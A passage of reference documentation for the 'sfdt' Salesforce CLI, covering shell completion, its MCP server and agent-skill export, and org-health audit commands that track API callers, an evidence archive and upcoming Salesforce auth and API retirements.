| Salesforce CLI plugin (`sf plugins install @sfdt/plugin`) | Installs nothing; prints `sf plugins update` (and `sf plugins install @sfdt/plugin@latest` if the plugin stays behind) |
| Container image | Installs nothing; prints the new image tag to pull and to use in CI, for example `docker pull ghcr.io/scoobydrew83/sfdt:<version>` |

The plugin route is recognised from the Salesforce CLI's own plugin directory (its `package.json` lists `@sfdt/plugin`); the container route from `/.dockerenv` or `/run/.containerenv`.

### sfdt completion

Print a shell completion script for bash, zsh or fish.

```bash
source <(sfdt completion bash)                              # ~/.bashrc
source <(sfdt completion zsh)                               # ~/.zshrc, after compinit
sfdt completion fish > ~/.config/fish/completions/sfdt.fish
```

The script is generated from sfdt's own command tree, the same tree `generated/commands.json` is written from, so it completes every command, every subcommand at any depth (`sfdt apex trace start`) and every flag of the command you are on. It is a snapshot: after upgrading sfdt, regenerate it (the `source <(...)` form does this on every new shell).

---

### sfdt mcp start

Start the MCP server, which offers sfdt to AI agents and IDEs over standard input and output. A client starts it; [MCP.md](MCP.md) has the client setup, the tools and who confirms a write to an org.

| Option | Description |
|--------|-------------|
| `--toolsets <list>` | Offer only the tools of these groups, comma-separated: `config-utils`, `core`, `metadata`, `org-health`, `testing-quality`, or `all` (the default). An empty list is an error. Environment: `SFDT_MCP_TOOLSETS` |
| `--read-only` | Offer no tool that changes an org or writes files into the project, and refuse a call to one. sfdt still writes its own logs and caches. Environment: `SFDT_MCP_READ_ONLY=true` |

```bash
sfdt mcp start --toolsets core,metadata --read-only
```

### sfdt skills export

Copy the agent skills bundled with sfdt into a project, one folder per skill, so a coding agent loads
a skill only when its description matches the task. Run it from the project root.

```bash
sfdt skills export --target agents      # .agents/skills/<name>/ + AGENTS.md (Codex, Cursor, Windsurf)
sfdt skills export --target claude      # .claude/skills/<name>/ (Claude Code)
sfdt skills export --target pack --out ../sfdt-skills   # an `npx skills add` pack (manifest.json + skills/)
```

| Target | Writes |
|---|---|
| `agents` | `.agents/skills/<name>/` for every skill and every toolset skill; an sfdt block in `AGENTS.md` with the skill list and the sfdt command table; `llms.txt` with links to both. Text in `AGENTS.md` and `llms.txt` outside the `<!-- sfdt:begin -->` / `<!-- sfdt:end -->` markers is never changed; without markers the block is appended. Only a marker on a line of its own, outside a code fence, counts. Fences are read as CommonMark reads them: one opened after a list marker (``- ```md``, ``1. ```md``, `- ~~~`), inside a block quote, or after a tab inside a list item is a fence, and it ends where its list item or quote ends. A begin marker with no end, an end with no begin, more than one block, or a file that ends inside an unclosed code fence stops the export with an error naming the file and line (exit 1, an error envelope under `--json`) and nothing is written. The export stops the same way wherever it cannot tell for certain whether a marker is inside a fence, instead of guessing: a fence that only looks like one in the raw text (indented four spaces or a tab, or still open when its list item or quote ends, including at the end of the file), a fence inside an HTML block (after `<div>` with no blank line between), a marker inside a `<pre>`, `<script>`, `<style>` or `<textarea>` block or inside an HTML comment opened on a line above it (and a file that ends inside one that is never closed), and the few lines Markdown parsers read differently (a heading underline below a paragraph that starts with `[`, an empty list item or one not numbered 1 right after indented code, an HTML tag on a line that may still belong to the paragraph above), when they change which lines read as markers. A byte order mark at the start of the file is kept and is not part of line 1. Characters that hide or move a line start (a lone carriage return, U+2028, U+2029, a form feed, a zero-width or other invisible character, a no-break space, a braille blank U+2800) stop the export the same way when they change which lines read as markers or code fences; elsewhere in the file they change nothing. The reading is checked against a CommonMark parser (micromark) on generated files; tables, footnotes and other Markdown extensions are not read |
| `claude` | `.claude/skills/<name>/` for every skill and every toolset skill |
| `pack` | `manifest.json` and `skills/` under `--out` (default `./sfdt-skills-pack`) |

Eval seeds (`evals/`) are never copied.

That Codex, Cursor and Windsurf discover skills in `.agents/skills/` and read `AGENTS.md` is taken
from their documentation; it was not tested with those agents.

**Generated agent context.** The toolset skills, the command table and `llms.txt` are generated from
sfdt's command catalog (`generated/commands.json`, shipped in the package), so they follow the
installed sfdt version; export again after upgrading. There is one toolset skill per group of sfdt
MCP tools (`sfdt-toolset-core`, `-testing-quality`, `-metadata`, `-org-health`, `-config-utils`).
Each lists the commands behind those tools as shell commands with `--json` where the command takes
it, marks the ones that change the org or project, and tells the agent to ask before running them,
so an agent with skills but no MCP connection has the same capabilities. The `AGENTS.md` block points
agents to `sfdt ci describe --json` for the project's pipeline rules.

**Deprecated targets.** `cursor`, `codex` and `windsurf` still work as aliases of `agents`: they write
the `agents` layout and print one deprecation line on stderr (and a warning in the `--json` envelope).
They no longer write `.cursorrules`, `.codexrules` or `.windsurfrules`. The `claude` target no longer
writes `.clauderules` or `.claudecode.json`. A legacy file left from an earlier export is kept, and a
note on stderr (and a warning in the `--json` envelope) says it is no longer written.

**Options:**

| Option | Description |
|---|---|
| `--target <target>` | `agents`, `claude` or `pack` (`cursor`, `codex`, `windsurf`: deprecated aliases of `agents`) |
| `--out <dir>` | Output directory for `--target pack` |
| `--json` | Emit `{ ok, target, requestedTarget, skillsCount, files }` in the JSON envelope |

---

## Commands: Org Health & Operations

Native, clean-room reimplementations of org diagnose/audit, monitoring/backup, documentation, data-set, and scratch-org workflows — no AGPL dependency. Each command queries the org through a shared SOQL helper and writes a normalised JSON snapshot (`logs/audit-latest.json`, `logs/monitor-latest.json`) that the web dashboard, the MCP server, and the [VS Code extension](https://marketplace.visualstudio.com/items?itemName=sfdt.sfdt-devtools) all read.

---

### sfdt audit

Diagnose org health. Runs one check or all of them, prints a normalised result set, and writes `logs/audit-latest.json`.

```bash
sfdt audit                       # run all checks against the default org
sfdt audit all --org production
sfdt audit licenses --json
```

**Arguments:**

| Argument | Description |
|---|---|
| `[check]` | One of `audittrail`, `licenses`, `mfa`, `mfa-readiness`, `soap-logins`, `oauth-flows`, `unused-apex`, `inactive-users`, `api-versions`, `inactive-flows`, `unused-permsets`, `connected-apps`, `field-descriptions`, `apex-unreferenced`, `lint-access`, `inactive-validations`, `inactive-workflows`, `lint-access-fields`, or `all` (default). `callermap` and `archive` are separate subcommands, described below, and are not part of `all`. |

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--json` | Emit the normalised snapshot as JSON |
| `--notify` | Send the snapshot to configured notification channels |
| `--index` | Also run the `monitor` checks and group every result under the eight AI-Readiness Index dimensions (see below) |

`audit` now runs ~15 checks — in addition to the originals it covers inactive flows, inactive validation rules, inactive workflow rules, unused permission sets, connected apps, missing field descriptions, unreferenced Apex, and object- and field-level access lint. Pass `--notify` to dispatch the resulting snapshot through the notifier. Beta/license-gated checks degrade to `warn` (never `error`) when the org can't run them, so a missing API never fails CI.

`apex-unreferenced` splits its query when Salesforce's limit of 2,000 dependency rows cuts the answer off, so a class in use is not listed because of that limit. Salesforce leaves reports out of this data: check them yourself before you delete a class.

Exits non-zero when any check reports `fail` **or** `error` status, so an unreachable org or a missing permission can't read as healthy in CI. Check thresholds are configured under the `audit` block in `.sfdt/config.json`.

The `api-versions` check (and `sfdt versions`) flags components below `audit.minApiVersion` (default 45) and, by default, components more than `audit.apiVersionWarnBehind` = 8 versions behind the org's newest API version: the org max minus nine and older, about three years. That is the same cut as Salesforce Code Analyzer's `AvoidOldSalesforceApiVersions` rule (versions three or more years old). Set `apiVersionWarnBehind` to `0` to turn the relative check off; older `.sfdt/config.json` files written by `sfdt init` carry `0` and keep the old behaviour until changed.

#### AI-Readiness Index evidence (`--index`)

```bash
sfdt audit --index --org production          # grouped report + logs/index-latest.md
sfdt audit --index --json                    # the same evidence as a JSON envelope
```

Runs every `audit` and `monitor` check, then groups the results under the eight dimensions of
the AI-Readiness Index: automation sprawl, dependency risk, documentation coverage,
permissions hygiene, dead metadata, data quality, change safety and AI-groundability.

The pack is **evidence for a person scoring the org, not a score**. Each dimension shows the
worst check under it, the checks themselves, any mapped check that did not run, and a note on
what the checks cannot see (data quality has no automated checks at all). The run refreshes
`logs/audit-latest.json` and `logs/monitor-latest.json`, so the GUI and the Chrome Org Health
panel see the same data, and writes the grouped result to `logs/index-latest.json` plus a
paste-ready `logs/index-latest.md`. The Chrome Org Health panel has the same grouping under
**Index view**, with a **Copy evidence pack** button that produces the same Markdown.

The dimension mapping lives in `@sfdt/flow-core` (`readiness-index.ts`), so every surface groups
identically. The exit code follows the plain audit rule: non-zero when any audit or monitor
check reports `fail` or `error`.

An `--index` run has the same lifecycle as running `audit` and `monitor` separately. Both
snapshots are archived and indexed for `sfdt history`, and `--notify` dispatches both.

**One org per pack.** Every `audit` and `monitor` snapshot now records the org ID it ran against.
The Chrome Index view leaves out any snapshot whose org doesn't match the org open in the browser,
including snapshots from older CLIs that carry no org ID. It says so at the top of the view and
at the top of the copied pack, so one org's findings are never presented as another's. Run
`sfdt audit --index` against the org you are assessing to refresh both snapshots together.

#### The caller inventory (`callermap`)

```bash
sfdt audit callermap --org my-org                        # who calls the APIs, and what a retirement breaks
sfdt audit callermap --org my-org --days 90 --json       # a longer window, as a JSON envelope
sfdt audit callermap --probe --org my-sandbox            # only check which data sources can be read
```

`callermap` lists the clients that sign in to the org or call its APIs, per API type and API version,
and marks the ones an announced Salesforce retirement affects. It is a separate subcommand, not part
of `all`. It is read-only: it writes nothing to the org or to the project.

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--days <n>` | Lookback window, 1–180 (default 30) |
| `--json` | Emit the result as a JSON envelope, with every caller |
| `--probe` | Only check which data sources the org exposes (see below) |

**Two sources, counted apart.** Sign-ins and calls are never added together: one integration can be
in both.

- `LoginHistory`: sign-ins, grouped by user, login type and subtype, API type and version,
  application, client version and status. Browser sign-ins, also through single sign-on, are left out and
  counted. When a query
  returns the most groups it can (2,000), the window is split and read again in parts, up to 100
  queries.
- `EventLogFile`, event type `ApiTotalUsage`: every SOAP, REST and Bulk API call. Each daily log is
  downloaded to a private temporary folder, read as a stream and deleted. (If the process is killed,
  the folder `sfdt-eventlog-*` in the system's temporary directory can stay behind: delete it, it
  holds a raw log.)

**Days the org no longer has.** Where `sfdt audit archive` has stored a day of the same org completely,
the calls of that day come from the archive in `<logDir>/evidence-archive`, and the report says which
days those are. A day that is stored only in part (its log was cut, or it has hourly logs) is read from
the org again when the log is still there; otherwise the stored part is used and the day is named as
partial. Sign-ins are not archived.

**For each source the report says** what was asked for, what was really there (the oldest and newest
row or log date), and what is missing and why. Logs dated before the window do not count as history: an
org can hold sample logs that are years old. Usernames, e-mail addresses, IP addresses and user ids in
an error message of the Salesforce CLI are masked. A source is `read`, `partial`, `empty` or
`unreadable`.

| What you see | Why |
|---|---|
| "no log for 29 of the 30 days" | Without the Event Monitoring add-on an org keeps these logs for one day; with it, 30 days by default |
| "no log exists" | No API calls, yesterday's log is not written yet, or the org writes no log files: turn on "Generate Event Log Files" in Setup, Event Monitoring Settings |
| "only the running user's own logins" | The user has neither Manage Users nor Monitor Login History; Salesforce then returns only their own rows without an error |
| `EventLogFile` unreadable | Reading it takes the View Event Log Files and API Enabled user permissions |
| "only part of … could be read" | The archive holds a part of that day and the org no longer has the whole log |
| "there are only hourly logs of …" | The org has no daily log for that day; its hourly logs are counted, but some hours may be missing |
| "was only partly read" | The log came back shorter than Salesforce says it is, or some rows do not match its header |

**The answer** is one of `affected`, `possible` (a caller may be affected but the data cannot say),
`none-found`, `no-data` or `unreadable`, with a sentence that names the window and the sources. "No
affected callers" is only ever said about what was read; `complete` in the JSON says whether that was
everything asked for. When no sign-in or call that was read has an API version, the sentence starts with
that count ("5 of 5 sign-in(s) or call(s) have no API version on record …"); otherwise the count of those
without one comes after the answer. Affected callers do not fail the run (exit 0), as a `warn` does not fail
`sfdt audit`. When no source can be read the command exits non-zero, with `--json` as an error
envelope that holds the report under `data`.

**The list of callers has a limit, the counts have none.** Per source the report lists up to 5,000
callers that a retirement affects or may affect and up to 5,000 others, and a log is reduced to as many
before it is added (2,000 of each for a day that `sfdt audit archive` stored). The total of each source,
the totals per rule (`summary.byRule` and `summary.possibleByRule` in the JSON) and the answer count
every sign-in and call all the same. When callers are left out, the source says how many sign-ins or
calls they made, and the conclusion and the section of each rule say how many of those a retirement
affects or may affect (`summary.notListed` in the JSON).

**The retirements** it marks (`callerRules` in `src/lib/data/retirement-registry.json`; last checked
against these Salesforce pages on 2026-12-23):

| What | Applies to | When | Source |
|---|---|---|---|
| API 30.0 and below | SOAP, REST and Bulk API calls | Retired: 7.0–20.0 in Summer '22, 21.0–30.0 in Summer '25. Salesforce's table starts at 7.0; a call on a version below that is marked as retired too, as `monitor deprecated-api` does | [Help 000389618](https://help.salesforce.com/s/articleView?id=000389618&type=1) |
| API 31.0–40.0 | SOAP, REST and Bulk API calls | Deprecated in Summer '27, calls fail from Summer '28 | [Help 005321531](https://help.salesforce.com/s/articleView?id=005321531&type=1) |
| SOAP `login()` | The `login()` call on API 31.0–64.0 (65.0 and later do not have it) | Summer '27 | [Help 005132110](https://help.salesforce.com/s/articleView?id=005132110&type=1) |
| OAuth username-password flow | Sign-ins with that flow | 20 February 2027 | [Trailhead](https://trailhead.salesforce.com/content/learn/modules/salesforce-architect-certification-maintenance-winter-27/discover-whats-new-with-platform-identity-and-access-management-for-winter-27) |
| OAuth user-agent flows | Sign-ins with those flows | 20 February 2027 | the same page |

The Use Any API Auth permission that SOAP `login()` needs since 1 December 2026 is not a row here:
`sfdt audit soap-logins` checks it per user.

**How SOAP `login()` is recognised.** In `LoginHistory`: an `ApiType` that starts with `SOAP`, or the
login subtype `SOAP API`. In the usage logs: `API_FAMILY` is `SOAP` and `API_RESOURCE` is `login`.
Other SOAP calls are not marked by that rule: they keep working with an OAuth token. A refused attempt
counts as a caller too, with the number that failed: on an org at API 68.0 a wrong password on API 31.0
left a row with `SOAP Partner` or `SOAP Enterprise`, `31.0` and the application `N/A`, and `login()` on
65.0 was refused with `INVALID_OPERATION`.

**What it cannot tell:**

- Which program a SOAP `login()` sign-in came from: `LoginHistory` usually has the application `N/A`
  there. It does name the user.
- The API version of an OAuth sign-in (Salesforce CLI, most connected apps): `ApiVersion` is `N/A`.
  Those rows count as "no API version", never as current or as old.
- Whether a call without a connected app id came through SOAP `login()` or through a session made
  another way. When the log has no such column at all, the report says that instead.
- The version of requests inside a composite request: API Total Usage logs only the outer one.
- `CLIENT_NAME` is whatever the client sends, and many send nothing.

The report names client programs, connected app ids and user ids, so check it before you share it.
The log columns with IP addresses, request URIs and session keys are not kept. In a client name, an
e-mail address, an IP address (IPv4 or IPv6) and text that looks like a token are masked, with one
exception: four numbers right after a name and a slash are kept when they look like a version
(`DataLoader/4.5.2.1`), so that two versions of a client are two callers. An address written that way with
small numbers (`etl/45.3.2.5`) is therefore kept too, and a version with larger numbers
(`Informatica/10.5.2.1`) can be masked.

##### The probe (`callermap --probe`)

The probe checks which login and API-usage data the org exposes, without listing any caller. It exits
non-zero when no source is readable at all, which usually means an auth or connection problem. With
`--json` that case is an error envelope, with the probe result under `data`.

The probe runs one query per source and reports each source as `readable`, `partial` (some fields
are missing, and the report names them) or `unreadable` (with the reason). It ends with a
heuristic answer to "can this data name the calling app?" (`yes`, `partly`, `no`, `unknown`) and
the signals behind it. A source that hits its row limit is marked (`truncated`), and its counts
then come from a partial sample and may be off in either direction; a capped LoginHistory sample
never yields a plain `yes`. A count that depends on a missing field is shown as unknown (`null` in
JSON), not as zero.

**What it reads:**

- `LoginHistory` over the window: login type and subtype, API type and version, application,
  client version, platform, source IP, status.
- `OauthToken`: connected app name, user, last used date, use count.
- `PermissionSet` and `PermissionSetAssignment`: which permission sets and profiles grant API
  access, and whether the org has the "Use Any API Client" permission
  (`PermissionsUseAnyApiClient`).
- `User`: active users by user type, profile, license, API-only and Modify All Data.
- `EventLogFile` (`ApiTotalUsage`, latest 7 of any date): log dates, how many are in the window
  (`logFilesInWindow`) and the column list (`LogFileFieldNames`). The probe never downloads log contents.

**What the probe never does:** write to the org, write to disk, download event log files, or print user
IDs, app names, IP addresses or any other record values. Org data is reduced to counts, Salesforce
field names and Salesforce picklist values (for example `ApiType`). Two things are shown as-is: the
org alias, and the text of any `sf` error, which can include the org's username or instance URL.
Check those before you share the output.

#### The evidence archive (`archive`)

```bash
sfdt audit archive --org production                      # store what is there now
sfdt audit archive --org production --update-baseline    # set the point to compare with
sfdt ci init --provider github --type archive            # a pipeline that runs it every day
```

An org without the Event Monitoring add-on keeps its API usage logs for one day, and Salesforce keeps
Setup Audit Trail rows for 180 days. `archive` stores them so that later questions can be answered,
and `callermap` reads the stored days back. **Run it every day**: a log that expires between two runs
is lost. It is a separate subcommand, not part of `all`, and it does not touch
`logs/audit-latest.json`.

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--days <n>` | Whole UTC days before today to fetch when they are not stored yet, 1–180 (default 7). After a long pause, or on the first run in an org with the add-on, ask for more |
| `--update-baseline` | Write the baseline from the last 7 days instead of comparing with it |
| `--notify` | Send the result to the configured notification channels (channel event `audit`) |
| `--json` | Emit the result as a JSON envelope |

**What is stored**, one JSON file per UTC day in `<logDir>/evidence-archive/<org id>/days/`:

| Source | Stored | Not stored |
|---|---|---|
| API Total Usage and Composite API event logs | Per caller: client name (masked as in `callermap`), connected app id, user id, API family and version, SOAP `login()` or not, number of calls. At most 2,000 callers per log; the totals per version count every call | The log itself, IP addresses, request URIs, request ids, session keys |
| Setup Audit Trail | Row id, time, action, section, user id, whether it was done as another user, and the severity `audittrail` gives it. At most 10,000 rows per day | The display text and the name of the delegated user: they hold names and addresses |
| Security Health Check | The score, on the day of the run | |

Running it again on the same day adds nothing twice. A log that was not read, or only partly, is tried
again on the next run, and a partial copy never replaces a complete one. `--days` looks back no further
than `audit.archiveRetentionDays`, and the summary says so when it was cut.

Folders are created with mode 0700 and files with 0600. One run at a time works on the archive of an
org: a second one waits up to 90 seconds and then stops with an error. A lock that a crashed run left
behind is taken over, at once on the same machine and after a minute elsewhere. Each file is replaced
in one step, so an interrupted run leaves the old one. A stored file that cannot be read, or has fields
missing, stops the run before anything is downloaded, and the error names the file. The archive folder
has to lie inside the project; when `logDir` itself is outside it (only with
`SFDT_ALLOW_UNSAFE_CONFIG=1`), inside `logDir`.

> **The archive is personal data.** It holds user ids, client names and who changed what in Setup. The
> folder has its own `.gitignore`, so git leaves it alone. In CI it is stored as an artifact:
> whoever can open the pipeline's artifacts can read it, and sharing one shares that data. The
> command prints counts, days, API types and versions only, never a caller or a user, and it masks
> usernames, e-mail addresses, IP addresses and user ids in error messages, so its output can go to a CI
> log. The exception is the org itself, which is shown as you name it: with `--org <username>` that
> username is in the output and in the notification. Use an alias in CI.

Day files older than `audit.archiveRetentionDays` (default 400, at least 30) are deleted on each run.

**What the checks say:**

| Check | `warn` | `error` |
|---|---|---|
| `usage-logs` | A log was not read or only partly; days without a run have no log; no log for the last 4 days; no log exists at all | The logs could not be listed (it takes the View Event Log Files and API Enabled user permissions) |
| `composite-logs` | As above for a log that was not read. No log at all is `ok`, and the summary says so | The logs could not be listed |
| `audit-trail` | A day has more rows than the limit | The rows could not be read |
| `health-score` | The org returned no score | The score could not be read |
| `regression` | `--update-baseline` found no fully read day; or the baseline has this org but no earlier day is stored (the first run in this place, or a lost archive) | The baseline file could not be read |

One source that fails does not stop the others. As with `sfdt audit`, `fail` and `error` exit
non-zero and `warn` does not. `gaps` in the JSON lists every day without a usage log since the archive
began, with the reason: `no-log` (looked for on the next day, nothing there: also normal for a day
without API calls), `late` (first looked for later than that, so a log may have expired) or
`not-read`.

**The baseline** is `.sfdt/evidence-baseline.json`. Commit it. It holds calls per day, API family and
version, and the health score; no caller, no user, and the org only as a hash. `--update-baseline`
writes it from those of the last 7 whole UTC days whose daily log was fully read.

**When `regression` fails.** The last 7 whole days are compared with the baseline, each with the same
weekday, and only where both days were fully read and the day is later than the baseline's. It fails
when at least one of these is true:

- calls that an announced retirement affects (the table under `callermap`) use an API family and
  version that no day of the baseline has;
- the affected calls of a retirement that the baseline already has are at least 1.5 times those of the
  same weekdays in the baseline, and at least 100 more. Weekdays without such calls count as 0;
- the Security Health Check score is 5 or more points below the baseline's.

A day that is missing on either side is left out, so a gap or a shorter window does not raise an
alert. When no day can be compared the summary says "Not compared" and why, and gives no number of
regressions; the health score is still compared when both sides have one. `trend` in the JSON gives up to 90 days of calls, affected calls, Setup Audit
Trail rows and health scores; the console shows the last 14.

Tested against recorded and made-up answers, not yet against an org that has these logs. The column
names of the Composite API log are not in Salesforce's documentation in a form we could check: when
they differ from what is expected, the check says that the log could not be read.

#### The retirement radar (`retirements`)

```bash
sfdt audit retirements                              # default org + this repository
sfdt audit retirements --org prod --org uat         # several orgs in one report
sfdt audit retirements --repo-only                  # CI config and sfdx-project.json only, no org
sfdt audit retirements --fail-within 60 --json      # CI gate: non-zero when exposed and 60 days or less away
```

One report over a dated registry of Salesforce retirements, restrictions and removals
(`src/lib/data/retirement-registry.json`). For each entry it shows the date (or the release, when
Salesforce has named only a release), the days left (`IN EFFECT` once the date has passed), and the
exposure in each org and in the repository. `retirements` is a separate subcommand and is not part
of `all`.

| Entry | When |
|---|---|
| OAuth device flow restricted to local External Client Apps with a localhost callback | 30 November 2026 |
| SOAP `login()` needs the Use Any API Auth permission | 1 December 2026 |
| OAuth username-password flow for connected apps stops working | 20 February 2027 |
| OAuth user-agent and hybrid user-agent flows retire | 20 February 2027 |
| Salesforce CLI removes `force user password generate`, `permset assign`, `permsetlicense assign` | 1 March 2027 |
| Headless 360 MCP Server (Beta) retires | 8 March 2027 |
| SOAP `login()` on API 31.0–64.0 retires | Summer '27 |
| SOAP, REST and Bulk API 31.0–40.0 deprecated (calls fail from Summer '28) | Summer '27 |

Every entry quotes its Salesforce source (in the JSON output, under `sources`). Entries dated only
by release have no day count and never trip `--fail-within`. The registry is reviewed each
Salesforce release.

**Org exposure** comes from the audit checks: `oauth-flows` for the two OAuth flows, and
`soap-logins` for SOAP `login()` and the Use Any API Auth permission (the retirement entry counts
SOAP logins on API 31.0–64.0; the permission entry counts users at any API version who lack the
permission). Each org reads `exposed`
(with a count), `clear` (the check covered every login in the window and found none), `unknown`
(the check degraded, was capped, or the org could not be reached, with the reason) or
`not-measured` (no check covers the entry). An incomplete check is never `clear`. The OAuth flow
exposure carries the `oauth-flows` caveat, whatever it reads (`exposed`, `clear` or `unknown`):
which of its login-subtype values a live org confirmed and which it could not. The text report prints the
caveat under each org's line; the JSON report has it as `caveat` on each org.

**Repository exposure** comes from the CI config (`.github/workflows/*.yml`, `.gitlab-ci.yml`,
`bitbucket-pipelines.yml`, `azure-pipelines.yml`, `Jenkinsfile`, `.circleci/config.yml`) and
`sfdx-project.json`: token requests with `grant_type=password` (also as a quoted JSON key,
`"grant_type": "password"`), authorize requests with `response_type=token`, device-flow logins,
SOAP endpoints, API 31.0–40.0 URIs, a `sourceApiVersion` in 31.0–40.0, and the `force user`
commands the CLI removes. A match names the file, the line and the pattern, never the line's text,
because CI files can hold secrets; a `sourceApiVersion` match shows only the parsed number.

| Option | Description |
|---|---|
| `--org <alias>` | Org to measure; repeat for several (defaults to `config.defaultOrg`) |
| `--repo-only` | Measure the repository only; query no org |
| `--fail-within <days>` | Exit non-zero when an entry that is exposed in an org or the repository takes effect within `<days>` days, or already has |
| `--json` | Emit the report as a JSON envelope |

Without `--fail-within` the radar exits zero whatever it finds; `unknown` exposure never fails it.
It is read-only and writes no snapshot.

#### The `audittrail` check

Reads `SetupAuditTrail` over `audit.auditTrailLookbackDays` (default 30) and reports two
different things.

**Classified changes.** Each matching row carries a **severity** and a category. `critical`
covers changes to who can get in or what they can reach — password policy, session settings,
login IP ranges, Login-As, profile and permission-set assignment, connected apps, named
credentials, certificates. `elevated` covers the rest (deletions, password resets, users frozen
or deactivated). A `critical` row makes the check `fail`; `elevated` alone makes it `warn`.

**Velocity anomalies.** The lookback is split: the most recent
`audit.auditTrailVelocityWindowHours` (default 24) is the observation window, and everything
older is that user's own baseline. A user whose observed changes-per-day exceeds
`audit.auditTrailVelocityFactor` (default 3) × their baseline — and who cleared
`audit.auditTrailVelocityMinEvents` (default 10) in absolute terms — is reported with **both
rates**, so the number can be argued with. A user with no baseline activity is never flagged:
first-seen is not a spike. Velocity runs over every row, not just the classified ones, because a
burst of ordinary changes from one account is exactly the signal.

Because a `critical` change or an anomaly makes the check `fail`, the run exits non-zero — so
this is a **CI gate**, and it also clears the notifier's default `warn` threshold, so
`--notify` reaches Slack/Teams without extra configuration. The generated
`sfdt ci init --type monitor` templates now schedule `sfdt audit all --notify --json` alongside
the monitor run.

> **On completeness.** The sweep is capped at `audit.auditTrailMaxRows` (default 5000). When it
> hits the cap the summary says so **and velocity is skipped** — the rows lost to a cap are the
> oldest, which is precisely the baseline half of the split. This is deliberately not an
> "unpaginated" claim: `sf data query` paginates, but the whole result crosses a subprocess
> buffer, so an unbounded sweep of a busy org trades a silent truncation for a crash. Reporting
> what was cut beats claiming a completeness that can't be delivered.

#### The `soap-logins` check

Reads `LoginHistory` over `audit.soapLoginLookbackDays` (default 30) for SOAP API logins and
checks them against two rules: SOAP `login()` on API 31.0–64.0 retires in Summer '27, and since
1 December 2026 every user who signs in with SOAP `login()`, at any API version, needs the
**Use Any API Auth** permission. Logins are grouped per user, API version and application.
Salesforce refuses a filter on `ApiType` (it can be grouped, not filtered), so the query filters
only on `LoginTime`, counts logins grouped by user, API type, API version and application (up to
2000 groups, newest first), and picks out SOAP and the API version client-side. Every user with a
SOAP login, whatever its version, is checked for the permission (from `PermissionSetAssignment`,
counting only assignments that are active, not revoked and not expired, so profiles, permission
sets and permission set groups all count; a muting permission set is not applied). Each finding
carries `useAnyApiAuth` (`true`, `false`, or `null` when the permission could not be read) and
`inRetirementBand` (`true` for API 31.0–64.0, `false` outside it, or `null` when the login's API
version was not recorded or is not a number). A login is a finding when it is in the band, its
version is unknown, or its user lacks the permission or could not be checked; a login on API 65.0
or later by a user who holds the permission is not. The summary counts the retiring clients, the
clients with no recorded version, and the users without the permission at any version, and names
the Summer '27 retirement. Any finding makes the check `warn`. Like `oauth-flows`, it
reads whether the running user can see other users' logins (`seesAllUsers`); when that is not
established, the summary says so and the check is `warn`. In the JSON snapshot, `complete` is
`true` only when the login history was not capped at 2000 groups, the permission was read for every
user with a SOAP login, and the running user can see other users' logins.

#### The `oauth-flows` check

Salesforce stops the OAuth **username-password** flow for connected apps, and retires the
**user-agent** and **hybrid user-agent** flows, on 20 February 2027. This check reads
`LoginHistory` over `audit.oauthFlowLookbackDays` (default 30) and reports
every user and application that used one of those flows, grouped per flow, user and application,
with the number of attempts, how many succeeded (`succeeded`) and how many were refused
(`failed`), the last one and its status (`lastStatus`). Only Status `Success` is a sign-in; any
other status (for example `Username-Password Flow Disabled`) is a refused attempt. A client whose
every attempt was refused is reported as such (`signedIn: false`, "refused attempt(s), no
successful sign-in"), not as signed in, but it still counts as exposure, in the check and in the
retirement radar: the client is set up to use the retiring flow and has to be moved all the same.
The summary counts how many clients signed in and how many had refused attempts only. Move each to
the web server flow with PKCE (people) or the client credentials flow (server-to-server) in an
External Client App.

The flow is read from the `LoginSubType` field and compared after ignoring case, spaces, hyphens
and underscores (so `OAuth Username-Password`, `OAuth Username Password` and
`OAUTH_USERNAME_PASSWORD` are the same value). Every OAuth-related value of the `LoginSubType`
picklist sits in exactly one of three tables in `src/lib/audit-runner.js`, spelled as the org
returns it, with its reason beside it. `OAUTH_FLOW_LOGIN_SUBTYPES` holds the retiring flows:

| Flow | `LoginSubType` values |
|---|---|
| username-password | `OAuth Username-Password` |
| user-agent | `OAuth User-Agent`, `OAuth User-Agent for Hybrid Apps`, `OAuth User-Agent with ID Token` |

`OAUTH_NON_RETIRING_LOGIN_SUBTYPES` holds the OAuth flows Salesforce documents as flows of their
own and the retirement does not name: `OAuth Web Server`, `OAuth Web Server for Hybrid Apps`,
`OAuth Refresh Token`, `OAuth Refresh Token for Hybrid Apps`, `OAuth Client Credentials`,
`OAuth JWT Bearer`, `OAuth SAML Bearer Assertion`, `OAuth Token Exchange` and `OAuth Device` (the
device flow is restricted from 30 November 2026, its own radar entry, not retired on
20 February 2027).

`OAUTH_UNSETTLED_LOGIN_SUBTYPES` holds the values left unrecognised on purpose, because
Salesforce's documentation of the retirement does not settle them and its OAuth documentation
does not tie them to a named flow: `OAuth Token Exchange for Hybrid Apps`,
`OAuth User JWT Bearer API Login Token`, `OAuth OTP Login`, and, on a Remote Access login,
`Enterprise-Managed Authorization Token Exchange` and `Internal Salesforce Authentication`. An
OAuth login with one of these subtypes counts as unrecognised, so the answer is unknown rather
than a guess.

> **What a live org confirmed.** The tables were checked against a Developer Edition scratch org
> at API 68.0. A query returns the picklist label, and the value equals the label for every
> `LoginType` and `LoginSubType` entry. The username-password value comes from a real row of a
> refused attempt (Status `Username-Password Flow Disabled`), the JWT bearer value from real
> logins, and every other value from the org's full `LoginSubType` picklist. Not confirmed: a real
> user-agent row (Salesforce refuses the user-agent flow in that org, and writes no row) and a
> successful username-password login. Every summary, and the retirement radar, says so.

It counts rather than lists: one query counts every login in the window grouped by `LoginType`,
`LoginSubType` and `Status`, which classifies them all; a second, only when a retiring subtype was
counted, reads its clients grouped by subtype, status, user and application
(`LoginSubType IN (…)`, newest first). Each returns at most 2000 groups, the most one aggregate
query returns.

The check reports `ok` only when all of these hold: login history was returned (the query returned
at least one login), neither query hit 2000 groups, every login with a retiring subtype reached a
finding, no retiring flow was found, every OAuth
login (`LoginType` "Remote Access 2.0" or "Remote Access Client", or a subtype that starts with
"OAuth") has a subtype on the retiring or non-retiring table, and the running user can see other
users' logins. Otherwise it reports `warn`:

- An OAuth login with no subtype, or with a subtype on neither table (including the unsettled
  ones), has an unknown flow. The summary counts these logins and names up to five of the values.
- When the query returns no login at all, the summary says no login history was returned, so the
  answer is unknown.
- A query that hit 2000 groups leaves some logins unread.
